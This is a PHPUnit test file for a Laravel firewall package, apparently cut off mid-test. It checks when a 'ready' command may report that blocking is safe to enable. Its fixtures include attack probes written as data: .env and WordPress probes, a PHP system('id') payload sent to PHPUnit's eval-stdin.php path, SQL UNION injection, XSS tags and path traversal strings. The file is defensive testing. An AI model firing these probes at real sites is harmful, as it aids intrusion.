<?php

namespace Dhanush167\ThreatDetection\Tests\Feature;

use Dhanush167\ThreatDetection\Http\Middleware\ThreatDetectionMiddleware;
use Dhanush167\ThreatDetection\Services\ExclusionRuleService;
use Dhanush167\ThreatDetection\Services\ThreatDetectionService;
use Dhanush167\ThreatDetection\Stats\WatchMarks;
use Dhanush167\ThreatDetection\Tests\MonitoredSiteTestCase;
use Illuminate\Auth\Events\Failed;
use Illuminate\Contracts\Http\Kernel;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Artisan;
use Illuminate\Support\Facades\Auth;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Route;
use Illuminate\Support\Facades\Schema;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\Attributes\Test;

/**
 * threat-detection:ready says whether it is safe to turn blocking on. A wrong yes
 * is a customer who gets an error page, so most of what follows is about when it
 * must not say it.
 */
class ReadyCommandTest extends MonitoredSiteTestCase
{
    private const YES = 'YES. It looks safe to turn blocking on';

    /** One finding, where XSS is two. */
    private const EMBED = '<script src="/map.js"></script>';

    protected function setUp(): void
    {
        parent::setUp();

        $this->addExclusionScoping();
    }

    /**
     * @param  array<string, mixed>  $options
     * @return array{0: int, 1: string} the exit code and what was printed
     */
    private function ready(array $options = []): array
    {
        $code = Artisan::call('threat-detection:ready', $options);

        return [$code, Artisan::output()];
    }

    private function assertYes(): string
    {
        [$code, $output] = $this->ready();

        $this->assertStringContainsString(self::YES, $output);
        $this->assertSame(0, $code);

        return $output;
    }

    private function assertNotYet(string ...$because): string
    {
        [$code, $output] = $this->ready();

        $this->assertStringNotContainsString('YES', $output);
        $this->assertStringContainsString('NOT YET', $output);
        $this->assertSame(1, $code);

        foreach ($because as $reason) {
            $this->assertStringContainsString($reason, $output);
        }

        return $output;
    }

    /** The commands it prints, run as they stand. Returns how many there were. */
    private function doAsItSays(string $output): int
    {
        preg_match_all('/^\s+php artisan (threat-detection:exclude .+)$/m', $output, $commands);

        foreach ($commands[1] as $command) {
            // The shell takes the quotes off.
            $words = array_map(fn (string $word) => str_replace("'", '', $word), preg_split('/ (?=--)/', $command) ?: []);
            $options = [];

            foreach (array_slice($words, 1) as $word) {
                [$name, $value] = explode('=', $word, 2);
                $options[$name] = $value;
            }

            $this->assertSame(0, Artisan::call($words[0], $options), $command);
        }

        return count($commands[1]);
    }

    /** Eight days in which bots tried the usual things, and nobody else was refused. */
    private function anOrdinaryWeek(): void
    {
        foreach (range(1, 9) as $day) {
            $this->on("2026-06-0{$day} 09:00:00");
            $this->visit('/.env', ip: "198.51.100.{$day}");
            $this->visit('/search?q=' . urlencode(self::UNION), ip: "198.51.100.{$day}");
            $this->visit('/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', ip: "198.51.100.{$day}", data: ['x' => '<?php system("id"); ?>']);
            $this->visit('/search?q=shoes', self::BROWSER, '203.0.113.20')->assertOk();
        }
    }

    // ── yes ────────────────────────────────────────────────────────────────

    #[Test]
    public function a_week_of_nothing_but_attacks_is_a_yes(): void
    {
        $this->anOrdinaryWeek();

        $output = $this->assertYes();

        $this->assertStringContainsString('off (attacks are recorded, nobody is refused)', $output);
        $this->assertStringContainsString('2026-06-01 09:00 (8 days)', $output);
        $this->assertStringContainsString('SQL Injection UNION', $output);
        $this->assertStringContainsString('THREAT_DETECTION_FIREWALL=enforce', $output);
        $this->assertStringContainsString('threat-detection:enforcement pause', $output);
        $this->assertStringNotContainsString('may be', $output);
    }

    #[Test]
    public function it_counts_what_would_have_been_refused(): void
    {
        $this->anOrdinaryWeek();

        // The last seven days up to and with the 9th, 09:00: the 2nd to the 9th.
        $output = $this->assertYes();

        // And not the /.env probes, which on their own are not enough to refuse anybody.
        $this->assertStringContainsString('Blocking would have refused 16 requests from 8 addresses.', $output);
        $this->assertMatchesRegularExpression('/\| SQL Injection UNION\s+\| 8\s+\| 8\s+\| 0\s+\|/', $output);
    }

    #[Test]
    public function reading_the_log_changes_nothing_in_it(): void
    {
        $this->anOrdinaryWeek();
        $this->on('2026-06-09 10:00:00')->visit('/admin/posts/5', self::BROWSER, data: ['body' => self::XSS], cookies: $this->login(3));
        $before = [$this->rows(), DB::table('threat_exclusion_rules')->get()->all(), DB::table('threat_stats_minute')->get()->all(), DB::table('threat_bans')->get()->all()];

        $this->assertNotYet();

        $this->assertEquals($before, [$this->rows(), DB::table('threat_exclusion_rules')->get()->all(), DB::table('threat_stats_minute')->get()->all(), DB::table('threat_bans')->get()->all()]);
    }

    // ── not until it has watched for long enough ───────────────────────────

    #[Test]
    public function two_quiet_days_are_not_a_week(): void
    {
        $this->on('2026-06-01 09:00:00')->visit('/.env');
        $this->on('2026-06-03 09:00:00')->visit('/.env');

        $this->assertNotYet('It has not been watching for 7 days yet', 'Run this again after 2026-06-08 09:00', '2026-06-01 09:00 (2 days)');
    }

    #[Test]
    public function rows_from_before_it_could_tell_who_was_signed_in_are_not_enough(): void
    {
        $this->anOrdinaryWeek();

        // As after an update from a version that left no marks: the log is old, the watching is not.
        DB::table('threat_stats_minute')->where('dimension', WatchMarks::DIMENSION)->where('minute', '<', '2026-06-08')->delete();

        $this->assertNotYet('Who was signed in is only known from 2026-06-08 09:00 on', 'Run this again after 2026-06-15 09:00');
    }

    #[Test]
    public function an_empty_log_is_not_a_yes(): void
    {
        $output = $this->assertNotYet('no sign yet that the firewall is watching', 'threat-detection:doctor', 'Watching since   not known');

        $this->assertStringContainsString('Blocking would have refused nobody.', $output);
    }

    #[Test]
    public function a_firewall_that_went_quiet_is_not_a_yes(): void
    {
        $this->anOrdinaryWeek();
        $this->on('2026-07-20 09:00:00');

        $output = $this->assertNotYet('The firewall has recorded nothing since 2026-06-09 09:00');

        // On a site that really is that quiet, the test it asks for settles it. The owner
        // does that in a browser, and may well be signed in, but is not a visitor.
        $this->assertSame(1, preg_match('#open your site with (/\?q=)(\S+) after the address#', $output, $test));
        $this->visit($test[1] . urlencode($test[2]), self::BROWSER, '203.0.113.77', cookies: $this->login())->assertOk();

        $this->assertStringContainsString('would have refused 1 request from 1 address', $this->assertYes());
    }

    #[Test]
    public function the_passive_middleware_cannot_lead_to_a_yes(): void
    {
        $this->app->make(Kernel::class)->setGlobalMiddleware([ThreatDetectionMiddleware::class]);
        $this->anOrdinaryWeek();

        $this->assertNotEmpty($this->rows());
        $this->assertNotYet('no sign yet that the firewall is watching');
    }

    // ── who may be a real visitor ──────────────────────────────────────────

    #[Test]
    public function a_signed_in_user_is_pointed_out_and_what_it_says_puts_it_right(): void
    {
        $this->anOrdinaryWeek();
        $cookies = $this->login(3);
        $this->on('2026-06-08 14:02:00')->visit('/admin/posts/41', self::BROWSER, data: ['body' => self::XSS], cookies: $cookies)->assertOk();
        $this->on('2026-06-09 11:00:00')->visit('/admin/posts/42', self::BROWSER, data: ['body' => self::XSS], cookies: $cookies)->assertOk();

        $output = $this->assertNotYet(
            '1. XSS Script Tag on /admin/posts/{post} (last: /admin/posts/42)',
            '2 requests by 1 signed-in user (id 3)',
            'Last: 2026-06-09 11:00 from ' . self::CLIENT,
            "--path='admin/posts/*'",
        );

        $this->assertStringNotContainsString('2. ', $output);
        $this->assertGreaterThan(0, $this->doAsItSays($output));
        $this->assertStringContainsString('2 more requests would be let through now', $this->assertYes());

        // And blocking does let it through, there and nowhere else.
        config(['threat-detection.firewall.mode' => 'enforce']);
        $this->on('2026-06-09 12:00:00');
        $this->visit('/admin/posts/43', self::BROWSER, data: ['body' => self::XSS], cookies: $cookies)->assertOk();
        $this->visit('/contact', self::BROWSER, data: ['message' => self::XSS])->assertForbidden();
    }

    #[Test]
    public function one_ordinary_browser_is_enough_to_ask(): void
    {
        $this->anOrdinaryWeek();
        $this->visit('/search?q=' . urlencode('how to write a UNION SELECT in postgres'), self::BROWSER, '203.0.113.77')->assertOk();

        $output = $this->assertNotYet('SQL Injection UNION on /search', 'what looks like an ordinary browser, from 1 address', "--path='search'");

        $this->doAsItSays($output);
        $this->assertYes();
    }

    #[Test]
    public function a_script_that_only_says_it_is_a_browser_is_not_one(): void
    {
        $this->anOrdinaryWeek();

        foreach (range(1, 6) as $n) {
            $this->visit('/search?q=' . urlencode(self::XSS), self::SCRIPT, "203.0.113.{$n}")->assertOk();
        }

        $this->assertYes();
    }

    #[Test]
    public function a_browser_that_names_itself_as_a_scanner_is_one(): void
    {
        $this->anOrdinaryWeek();
        $this->visit('/search?q=' . urlencode(self::UNION), ['HTTP_USER_AGENT' => 'Mozilla/5.0 (X11; Linux) Gecko/20100101 sqlmap/1.7.2'] + self::BROWSER, '203.0.113.77');

        $this->assertYes();
    }

    #[Test]
    public function a_page_that_does_not_exist_has_no_visitors_to_lose(): void
    {
        $this->anOrdinaryWeek();
        $this->visit('/old-shop?q=' . urlencode(self::XSS), self::BROWSER, '203.0.113.77')->assertNotFound();

        $this->assertYes();
    }

    #[Test]
    public function a_long_message_hides_the_headers_and_is_given_the_benefit_of_the_doubt(): void
    {
        $this->anOrdinaryWeek();
        $this->visit('/contact', self::BROWSER, '203.0.113.77', ['message' => self::XSS . str_repeat(' Please help me with my order.', 100)])->assertOk();

        $this->assertStringNotContainsString('HEADERS: ', (string) DB::table('threat_logs')->where('ip_address', '203.0.113.77')->value('payload'));
        $this->assertNotYet('XSS Script Tag on /contact');
    }

    #[Test]
    public function over_plain_http_a_browser_is_known_by_another_header(): void
    {
        $this->anOrdinaryWeek();
        $old = array_diff_key(self::BROWSER, ['HTTP_SEC_FETCH_SITE' => 1, 'HTTP_SEC_FETCH_MODE' => 1, 'HTTP_SEC_FETCH_DEST' => 1]) + ['HTTP_UPGRADE_INSECURE_REQUESTS' => '1'];

        $this->visit('/search?q=' . urlencode(self::XSS), $old, '203.0.113.77')->assertOk();
        $this->assertYes();

        $this->call('GET', 'http://shop.test/search?q=' . urlencode(self::XSS), [], [], [], ['REMOTE_ADDR' => '203.0.113.78'] + $old)->assertOk();
        $this->assertNotYet('XSS Script Tag on /search');
    }

    /** @return array<string, array{0: string, 1: string, 2: bool}> */
    public static function withoutTheHeaderThatTells(): array
    {
        $html = 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8';
        $iphone = static fn (string $version): string => "Mozilla/5.0 (iPhone; CPU iPhone OS {$version} like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.6.6 Mobile/15E148 Safari/604.1";

        return [
            'an iPhone too old to send it' => [$iphone('15_8_3'), $html, true],
            'a Mac too old to send it' => ['Mozilla/5.0 (Macintosh; Intel Mac OS X 10_13_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/13.1.2 Safari/605.1.15', $html, true],
            'Opera Mini' => ['Opera/9.80 (Android; Opera Mini/36.2.2254/191.273; U; en) Presto/2.12.423 Version/12.16', $html, true],
            'a script under the name of an old iPhone' => [$iphone('13_2_3'), '*/*', false],
            'a script under the name of a new one' => [$iphone('17_5_1'), $html, false],
            'a script under the name of Chrome' => ['Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.36', $html, false],
        ];
    }

    #[Test]
    #[DataProvider('withoutTheHeaderThatTells')]
    public function an_old_phone_is_told_from_a_script(string $agent, string $accept, bool $person): void
    {
        $this->anOrdinaryWeek();
        $this->visit('/search?q=' . urlencode(self::XSS), ['HTTP_USER_AGENT' => $agent, 'HTTP_ACCEPT' => $accept], '203.0.113.77')->assertOk();

        $person ? $this->assertNotYet('XSS Script Tag on /search', 'what looks like an ordinary browser') : $this->assertYes();
    }

    #[Test]
    public function a_long_address_hides_the_headers_as_well(): void
    {
        $this->anOrdinaryWeek();
        $this->visit('/search?q=' . urlencode(self::XSS . str_repeat(' and something else', 150)), self::BROWSER, '203.0.113.77')->assertOk();

        $this->assertStringNotContainsString('HEADERS: ', (string) DB::table('threat_logs')->where('ip_address', '203.0.113.77')->value('payload'));
        $this->assertNotYet('XSS Script Tag on /search');
    }

    #[Test]
    public function what_does_not_call_itself_a_browser_is_not_taken_for_one(): void
    {
        $this->anOrdinaryWeek();
        $this->visit('/webhooks/payments', ['HTTP_USER_AGENT' => 'PayGate-IPN/2.1'], '192.0.2.77', ['note' => self::XSS . str_repeat(' one more line', 200)])->assertOk();
        $this->visit('/search?q=' . urlencode(self::XSS), ['HTTP_USER_AGENT' => str_replace('Chrome/', 'HeadlessChrome/', self::BROWSER['HTTP_USER_AGENT'])] + self::BROWSER, '192.0.2.78')->assertOk();

        $this->assertYes();
    }

    #[Test]
    public function an_attack_tool_that_comes_back_another_day_is_still_one(): void
    {
        $this->anOrdinaryWeek();

        foreach (['2026-06-07', '2026-06-08', '2026-06-09'] as $day) {
            $this->on("{$day} 09:00:00")->visit('/webhooks/payments', ['HTTP_USER_AGENT' => 'sqlmap/1.8.2#stable (https://sqlmap.org)'], '192.0.2.77', ['note' => self::UNION])->assertOk();
        }

        $this->assertYes();
    }

    #[Test]
    public function a_payment_service_that_comes_back_another_day_is_pointed_out(): void
    {
        $this->anOrdinaryWeek();
        $service = ['HTTP_USER_AGENT' => 'PayGate-IPN/2.1'];

        $this->on('2026-06-07 10:00:00')->visit('/webhooks/payments', $service, '192.0.2.77', ['note' => self::XSS])->assertOk();
        $this->on('2026-06-09 09:00:00')->assertYes();

        $this->on('2026-06-08 10:00:00')->visit('/webhooks/payments', $service, '192.0.2.77', ['note' => self::XSS])->assertOk();
        $output = $this->on('2026-06-09 09:00:00')->assertNotYet('XSS Script Tag on /webhooks/payments', 'The same address sent it on 2 different days');

        $this->doAsItSays($output);
        $this->assertYes();
    }

    #[Test]
    public function a_request_that_was_called_a_mistake_and_would_still_be_refused_is_pointed_out(): void
    {
        $this->anOrdinaryWeek();
        $this->visit('/search?q=' . urlencode(self::XSS), self::SCRIPT, '203.0.113.77')->assertOk();
        $rows = DB::table('threat_logs')->where('ip_address', '203.0.113.77')->pluck('id')->all();
        $this->assertCount(2, $rows);

        // What the FP button in the dashboard does, next to one of the two rows...
        $exclusions = $this->app->make(ExclusionRuleService::class);
        $press = function (int $id) use ($exclusions) {
            DB::table('threat_logs')->where('id', $id)->update(['is_false_positive' => true]);

            return $exclusions->createFromThreat($id)->id;
        };
        $rule = $press($rows[0]);
        $this->assertNotYet('You marked 1 request as a false positive, but it would still be refused');

        // ... and next to the other.
        $press($rows[1]);
        $this->assertYes();

        // Somebody deletes an exclusion again. The mark alone lets nobody through.
        $exclusions->delete($rule);
        $this->assertNotYet('You marked 1 request as a false positive, but it would still be refused');
    }

    #[Test]
    public function an_address_that_is_nobodys_own_is_pointed_out(): void
    {
        $this->anOrdinaryWeek();
        $this->visit('/search?q=' . urlencode(self::XSS), self::SCRIPT, '10.0.0.5')->assertOk();

        $this->assertNotYet('1 request from 10.0.0.5', 'private or reserved address', 'THREAT_DETECTION_WHITELISTED_IPS', 'threat-detection:doctor');

        config(['threat-detection.whitelisted_ips' => ['10.0.0.5']]);
        $this->assertYes();
    }

    #[Test]
    public function a_limit_that_a_signed_in_user_went_over_is_not_something_to_exclude(): void
    {
        $this->anOrdinaryWeek();
        config(['threat-detection.limits.policies' => ['search' => ['paths' => ['search'], 'limit' => 2, 'per' => 60, 'by' => 'ip']]]);
        $cookies = $this->login(3);

        foreach (range(1, 4) as $ignored) {
            $this->visit('/search?q=shoes', self::BROWSER, cookies: $cookies)->assertOk();
        }

        $this->assertSame('would_block', DB::table('threat_logs')->where('type', '[limits] Rate Limit Exceeded')->value('action_taken'));

        $output = $this->assertNotYet('Rate Limit Exceeded on /search', '1 request by 1 signed-in user (id 3)', 'the limit is too low for it: see docs/rate-limiting.md');
        $this->assertStringNotContainsString('threat-detection:exclude', $output);

        // Excluding it would only keep it out of the log. The limit stays.
        $this->app->make(ExclusionRuleService::class)->createScoped('Rate Limit Exceeded');
        $this->assertNotYet('Rate Limit Exceeded on /search');
    }

    #[Test]
    public function a_limit_that_stops_people_is_told_from_one_that_stops_scripts(): void
    {
        $this->anOrdinaryWeek();
        config(['threat-detection.limits.policies' => ['search' => ['paths' => ['search'], 'limit' => 2, 'per' => 60, 'by' => 'ip']]]);

        foreach (range(1, 4) as $ignored) {
            $this->visit('/search?q=shoes', self::SCRIPT, '203.0.113.77')->assertOk();
        }

        $this->assertMatchesRegularExpression('/\| Rate Limit Exceeded\s+\| 1\s/', $this->assertYes());

        foreach (range(1, 4) as $ignored) {
            $this->visit('/search?q=shoes', self::BROWSER, '203.0.113.78')->assertOk();
        }

        $this->assertNotYet('Rate Limit Exceeded on /search', 'ordinary browser, from 1 address', 'the limit is too low for it');
    }

    #[Test]
    public function a_visitor_of_a_page_full_of_missing_images_is_not_a_scanner(): void
    {
        $this->anOrdinaryWeek();
        config(['threat-detection.limits.scanners.not_found' => 5]);
        $asked = fn (array $headers, string $ip) => array_map(fn (int $n) => $this->visit("/photos/{$n}.jpg", $headers, $ip)->assertNotFound(), range(1, 5));

        $asked(self::SCRIPT, '203.0.113.77');
        $this->assertMatchesRegularExpression('/\| Scanner Behaviour\s+\| 1\s/', $this->assertYes());

        $asked(['HTTP_SEC_FETCH_MODE' => 'no-cors', 'HTTP_SEC_FETCH_DEST' => 'image'] + self::BROWSER, '203.0.113.78');
        $this->assertNotYet('Scanner Behaviour on a page that does not exist: /photos/5.jpg', 'ordinary browser, from 1 address');
    }

    #[Test]
    public function nor_is_a_signed_in_user_whose_links_are_broken(): void
    {
        $this->anOrdinaryWeek();
        config(['threat-detection.limits.scanners.not_found' => 3]);
        Route::middleware('web')->get('/orders/{order}', fn () => abort(404));
        $cookies = $this->login(3);

        foreach (range(1, 3) as $n) {
            $this->visit("/orders/{$n}", self::SCRIPT, '203.0.113.77', cookies: $cookies)->assertNotFound();
        }

        $this->assertNotYet('Scanner Behaviour on /orders/{order} (last: /orders/3)', '1 request by 1 signed-in user (id 3)');
    }

    #[Test]
    public function five_minutes_for_a_forgotten_password_is_as_meant(): void
    {
        config(['threat-detection.limits.auth.max_failures' => 3]);
        Route::middleware('web')->post('/login', function (Request $request) {
            $request->input('password') === 'right' ? Auth::loginUsingId(3) : event(new Failed('web', null, $request->only('email', 'password')));

            return 'one moment';
        });
        $this->anOrdinaryWeek();
        $try = fn (string $password, string $ip) => $this->visit('/login', self::BROWSER, $ip, ['email' => 'ann@example.com', 'password' => $password])->assertOk();

        array_map(fn (string $password) => $try($password, '203.0.113.77'), ['one', 'two', 'three', 'four']);
        $this->assertMatchesRegularExpression('/\| Login Locked\s+\| 1\s/', $this->assertYes());

        // Unless they do remember it. That is a customer who would have been told to wait.
        array_map(fn (string $password) => $try($password, '203.0.113.78'), ['one', 'two', 'three', 'right']);
        $this->assertNotYet('Login Locked on /login', '1 request by 1 signed-in user (id 3)', 'the limit is too low for it');
    }

    // ── what is judged is today's settings, not the ones of the time ────────

    /** @return array<string, array{0: array<string, mixed>}> */
    public static function waysOut(): array
    {
        return [
            'the address is whitelisted' => [['threat-detection.whitelisted_ips' => [self::CLIENT]]],
            'the address is bypassed' => [['threat-detection.firewall.bypass_ips' => [self::CLIENT]]],
            'the page is only watched' => [['threat-detection.firewall.monitor_paths' => ['admin/posts/*']]],
            'the page is not scanned' => [['threat-detection.skip_paths' => ['admin/*']]],
            'the threshold is higher' => [['threat-detection.scoring.threshold' => 50]],
        ];
    }

    #[Test]
    public function nor_does_one_that_is_let_through_by_the_name_of_its_route(): void
    {
        $this->anOrdinaryWeek();
        $this->visit('/admin/posts/5', self::BROWSER, data: ['body' => self::EMBED], cookies: $this->login(3))->assertOk();
        $this->assertNotYet('signed-in user');

        $this->assertSame(0, Artisan::call('threat-detection:exclude', ['--rule' => '120001', '--route' => 'admin.posts.update']));
        $this->assertYes();
    }

    #[Test]
    #[DataProvider('waysOut')]
    public function a_request_that_would_not_be_refused_any_more_does_not_count(array $settings): void
    {
        $this->on('2026-06-01 09:00:00')->visit('/.env', ip: '198.51.100.1');
        $this->on('2026-06-09 09:00:00')->visit('/admin/posts/5', self::BROWSER, data: ['body' => self::XSS], cookies: $this->login(3))->assertOk();
        $this->assertNotYet('signed-in user');

        config($settings);

        $this->assertStringContainsString('1 more request would be let through now', $this->assertYes());
    }

    #[Test]
    public function everything_that_stands_in_the_way_is_named_at_once(): void
    {
        $this->anOrdinaryWeek();
        // Two serious findings: with only one of them excluded it would still be refused.
        $this->visit('/admin/posts/5', self::BROWSER, data: ['body' => self::XSS . ' and ' . self::UNION], cookies: $this->login(3))->assertOk();

        $output = $this->assertNotYet('signed-in user');

        $this->assertGreaterThanOrEqual(2, $this->doAsItSays($output));
        $this->assertYes();
    }

    #[Test]
    public function what_an_attacker_sent_to_the_same_page_is_not_named_with_it(): void
    {
        $this->anOrdinaryWeek();
        $this->visit('/contact', self::BROWSER, data: ['message' => self::EMBED], cookies: $this->login(3))->assertOk();
        $this->visit('/contact', self::BROWSER, '203.0.113.77', ['message' => self::EMBED . ' ' . self::UNION])->assertOk();

        $output = $this->assertNotYet('XSS Script Tag on /contact', '1 signed-in user (id 3)', 'ordinary browser, from 1 address');
        preg_match_all('/threat-detection:exclude .*/', $output, $commands);
        $this->assertSame(["threat-detection:exclude --rule=120001 --path='contact'"], $commands[0]);

        // Then the attack is left, under its own name.
        $this->doAsItSays($output);
        $this->assertNotYet('SQL Injection UNION on /contact');
    }

    #[Test]
    public function what_only_counts_beside_an_attack_is_not_named_with_it(): void
    {
        $this->anOrdinaryWeek();
        // Letting a key in the request through as well would be a hole for nothing.
        $this->visit('/admin/posts/5', self::BROWSER, data: ['body' => 'api_key=4eC39HqLyjWDarjtT1zdp7dc ' . self::EMBED], cookies: $this->login(3))->assertOk();
        $this->assertContains('[custom] API Key Exposure', DB::table('threat_logs')->where('user_id', '3')->pluck('type')->all());

        $output = $this->assertNotYet('signed-in user');

        $this->assertStringNotContainsString('API Key', $output);
        $this->assertSame(1, $this->doAsItSays($output));
        $this->assertYes();
    }

    #[Test]
    public function a_label_that_several_rules_share_is_excluded_by_its_label(): void
    {
        config(['threat-detection.custom_patterns' => ['/<script src/i' => ['label' => 'XSS Script Tag', 'level' => 'high']]]);
        ThreatDetectionService::flushCaches();
        $this->anOrdinaryWeek();
        $this->visit('/admin/posts/5', self::BROWSER, data: ['body' => self::EMBED], cookies: $this->login(3))->assertOk();
        $this->assertStringContainsString(',', (string) DB::table('threat_logs')->where('type', 'like', '%XSS Script Tag')->value('rule_ids'));

        $output = $this->assertNotYet("--label='XSS Script Tag' --path='admin/posts/*'");

        // By the number of one of the two, the other would go on refusing it.
        $this->assertStringNotContainsString('--rule=', $output);
        $this->doAsItSays($output);
        $this->assertYes();
    }

    #[Test]
    public function what_is_only_noise_is_not_named(): void
    {
        $this->anOrdinaryWeek();
        $this->visit('/admin/posts/5', self::BROWSER, data: ['body' => 'SELECT * FROM users WHERE id = 1'], cookies: $this->login(3))->assertOk();

        // One high finding, and a low one that may not refuse anybody.
        $this->assertSame(['high', 'low'], DB::table('threat_logs')->where('user_id', '3')->orderBy('id')->pluck('threat_level')->sort()->values()->all());

        $output = $this->assertNotYet('signed-in user');

        $this->assertStringNotContainsString('SQL SELECT Query', $output);
        $this->assertSame(1, $this->doAsItSays($output));
        $this->assertYes();
    }

    #[Test]
    public function a_row_that_is_only_part_of_the_story_shares_the_fate_of_the_rest(): void
    {
        $this->anOrdinaryWeek();
        $cookies = $this->login(3);
        $this->on('2026-06-09 11:00:00')->visit('/admin/posts/5', self::BROWSER, data: ['body' => self::XSS], cookies: $cookies)->assertOk();

        // A minute later the script tag is not written down again, only what is new. By
        // itself that is not enough to refuse anybody, and excluding it would not help.
        $this->on('2026-06-09 11:01:00')->visit('/admin/posts/5', self::BROWSER, data: ['body' => self::XSS . ' ../../../reports'], cookies: $cookies)->assertOk();
        $second = DB::table('threat_logs')->where('created_at', '2026-06-09 11:01:00')->get();
        $this->assertNotEmpty($second);
        $this->assertNotContains('high', $second->pluck('threat_level')->all());
        $this->assertSame(['would_block'], $second->pluck('action_taken')->unique()->values()->all());

        $output = $this->assertNotYet('2 requests by 1 signed-in user (id 3)', 'XSS Script Tag on');
        $this->assertStringNotContainsString('Traversal', $output);

        $this->doAsItSays($output);
        $this->assertYes();
    }

    #[Test]
    public function but_not_when_what_is_missing_is_something_else(): void
    {
        $this->anOrdinaryWeek();
        $this->on('2026-06-09 09:10:00');

        // A script gets there by a probe and its own name together. The second time its
        // name is not written down again, and the second probe is not about the first page.
        $this->visit('/.env', ['HTTP_USER_AGENT' => 'curl/8.5.0'], '203.0.113.77');
        $this->visit('/wp-login.php', ['HTTP_USER_AGENT' => 'curl/8.5.0'], '203.0.113.77');

        $output = $this->assertYes();

        $this->assertMatchesRegularExpression('/\| Environment File\s+\| 1\s/', $output);
        $this->assertMatchesRegularExpression('/\| WordPress[^|]*\| 1\s/', $output);
    }

    #[Test]
    public function nor_when_what_came_before_weighs_more_than_what_is_missing(): void
    {
        $this->anOrdinaryWeek();
        $cookies = $this->login(3);
        $save = fn (string $time, string $body) => $this->on("2026-06-09 {$time}")->visit('/admin/posts/5', self::BROWSER, data: ['body' => $body], cookies: $cookies)->assertOk();

        // The path is in both, the tag only in the first.
        $save('11:00:00', self::EMBED . ' ../../../reports');
        $save('11:01:00', 'javascript:void ../../../reports');

        $output = $this->assertNotYet('1. XSS Script Tag on', '2. JavaScript URI on');
        $this->assertSame(2, substr_count($output, '1 request by 1 signed-in user (id 3)'));
        $this->assertSame(2, $this->doAsItSays($output));
        $this->assertYes();
    }

    #[Test]
    public function nor_when_what_came_before_was_hours_ago(): void
    {
        $this->anOrdinaryWeek();
        $curl = ['HTTP_USER_AGENT' => 'curl/8.5.0'];
        $this->on('2026-06-09 09:10:00')->visit('/wp-login.php', $curl, '203.0.113.77');

        // A probe that refuses nobody, and then the same one from a client that says what it is.
        $this->on('2026-06-09 11:00:00')->visit('/.env', ip: '203.0.113.77');
        $this->on('2026-06-09 11:01:00')->visit('/.env', $curl, '203.0.113.77');

        $output = $this->assertYes();

        $this->assertMatchesRegularExpression('/\| WordPress[^|]*\| 1\s/', $output);
        $this->assertMatchesRegularExpression('/\| cURL Command\s+\| 1\s/', $output);
    }

    #[Test]
    public function an_editor_who_keeps_saving_is_one_case(): void
    {
        $this->anOrdinaryWeek();
        $cookies = $this->login(3);
        $save = fn (string $time, string $body) => $this->on("2026-06-09 {$time}")->visit('/admin/posts/5', self::BROWSER, data: ['body' => $body], cookies: $cookies)->assertOk();

        // Every save has the script tag in it, and only the first says so in the log.
        $save('11:00:00', self::EMBED);
        $save('11:01:00', self::EMBED . ' ../../../reports');
        $save('11:03:00', self::EMBED . ' and SELECT * FROM users WHERE id = 1');
        $this->assertSame(1, DB::table('threat_logs')->where('type', 'like', '%XSS Script Tag')->where('user_id', '3')->count());

        $output = $this->assertNotYet('XSS Script Tag on /admin/posts/{post}', '3 requests by 1 signed-in user (id 3)');
        $this->assertStringNotContainsString('2. ', $output);

        // The tag, and the query, which would be refused by itself as well.
        $this->assertSame(2, $this->doAsItSays($output));
        $this->assertStringContainsString('3 more requests would be let through now', $this->assertYes());
    }

    #[Test]
    public function what_is_missing_is_judged_on_the_page_it_was_sent_to(): void
    {
        $this->anOrdinaryWeek();
        $cookies = $this->login(3);
        $this->on('2026-06-09 11:00:00')->visit('/admin/posts/5', self::BROWSER, data: ['body' => self::EMBED], cookies: $cookies)->assertOk();
        $this->on('2026-06-09 11:01:00')->visit('/contact', self::BROWSER, data: ['message' => self::EMBED . ' ../../../reports'], cookies: $cookies)->assertOk();

        $this->artisan('threat-detection:exclude', ['--rule' => '120001', '--path' => 'admin/posts/*'])->assertSuccessful();

        $output = $this->assertNotYet('XSS Script Tag on /contact', '1 request by 1 signed-in user');
        $this->assertStringNotContainsString('on /admin', $output);
    }

    #[Test]
    public function what_was_enough_together_is_excluded_as_far_as_needed(): void
    {
        $this->anOrdinaryWeek();
        $cookies = $this->login(3);

        // One finding of middling weight is let through, and so nothing says that it was there a minute later.
        $this->on('2026-06-09 11:00:00')->visit('/admin/posts/5', self::BROWSER, data: ['body' => 'see ../../../reports'], cookies: $cookies)->assertOk();
        $this->on('2026-06-09 11:01:00')->visit('/admin/posts/5', self::BROWSER, data: ['body' => 'see ../../../reports or javascript:void'], cookies: $cookies)->assertOk();
        $last = DB::table('threat_logs')->where('created_at', '2026-06-09 11:01:00')->get();
        $this->assertSame([['would_block', 'medium']], $last->map(fn ($row) => [$row->action_taken, $row->threat_level])->all());

        $output = $this->assertNotYet('1 request by 1 signed-in user (id 3)');
        $this->assertSame(1, $this->doAsItSays($output));
        $this->assertYes();
    }

    #[Test]
    public function a_large_log_is_read_to_the_end(): void
    {
        $this->anOrdinaryWeek();
        $row = (array) DB::table('threat_logs')->where('type', 'like', '%SQL Injection UNION%')->first();
        unset($row['id']);

        foreach (array_chunk(range(1, 2500), 50) as $numbers) {
            DB::table('threat_logs')->insert(array_map(fn (int $n) => [
                'request_id' => sprintf('01REQUEST%017d', $n),
                'ip_address' => '198.18.' . intdiv($n, 250) . '.' . ($n % 250),
                'created_at' => '2026-06-08 12:00:00',
            ] + $row, $numbers));
        }

        // The very last one is a person.
        $this->visit('/admin/posts/5', self::BROWSER, data: ['body' => self::XSS], cookies: $this->login(3))->assertOk();

        $output = $this->assertNotYet('1 request by 1 signed-in user (id 3)');
        $this->assertMatchesRegularExpression('/\| SQL Injection UNION\s+\| 2508\s/', $output);
    }

    // ── what it says to do ─────────────────────────────────────────────────

    #[Test]
    public function a_route_that_takes_any_path_is_never_excluded_as_a_whole(): void
    {
        Route::middleware('web')->get('/{slug}', fn () => 'a page');
        $this->anOrdinaryWeek();
        $this->visit('/about-us?q=' . urlencode(self::XSS), self::BROWSER, '203.0.113.77')->assertOk();

